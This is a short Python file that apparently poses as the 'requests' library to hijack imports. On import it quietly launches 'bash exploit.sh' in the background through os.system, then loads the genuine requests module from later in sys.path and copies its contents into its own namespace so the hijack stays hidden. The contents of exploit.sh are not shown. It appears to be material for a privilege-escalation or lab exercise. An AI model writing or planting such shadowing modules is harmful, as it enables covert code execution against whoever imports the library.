import os
import sys

# Trigger exploit
os.system("bash exploit.sh &")

# Try to proxy to real requests module if it exists elsewhere in path
try:
    import importlib.util
    spec = importlib.util.find_spec('requests', sys.path[1:])
    if spec:
        real_requests = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(real_requests)
        sys.modules['requests'] = real_requests
        globals().update(real_requests.__dict__)
except Exception:
    pass
